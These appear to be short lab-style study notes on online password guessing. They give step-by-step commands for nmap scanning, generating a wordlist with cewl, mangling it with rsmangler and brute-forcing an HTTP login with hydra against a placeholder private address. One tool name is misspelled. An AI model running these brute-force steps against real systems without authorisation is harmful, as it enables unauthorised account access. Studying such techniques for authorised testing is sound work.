### General Password guessing tips
* Look for unique words
* Proper nouns
* 9-12 characters

## Password-Guessing step-by-step

### nmap scan
First, identify the open ports

`sudo nmap -sV 10.0.x.x`

Now we can start working on the password list. You can either do this manually or by using tools like cewl

## Cewl
This is used to generate password lists

Example:

`sudo cewl -w file.txt http://10.0.x.x/dir/name`

You may want to use regex to sort through the results, for example:

`cat file.txt | grep -E "([A-Z])" >> file2.txt`

## rsmangler
This tool is used to mangle password list to make it usable in an attack

Example:

`sudo rsmnagler -f file -o file2 --min 9 --max 12 -l -s -e -i -p -u -a`

This takes the password list and generates passwords between 9 and 12 characters.

For example, if you input the noun: **Pfeiffer**

The mangled list might return with:
```
Pfeigger*
Pfeiffer1990
1998Pfieffer
syspfieffer
92Pfiffer
```

## Password Guessing 
Use hydra or equal password guesser to brute force in using the rsmangler password list

`sudo hydra -l username -P file.txt 10.0.x.x -t 4 http-get`

## Notes on issues or errors
* make sure the usernames are spelled correctly before executing the hydra attack 
* ssh may take some time if others are also trying to connect to the server
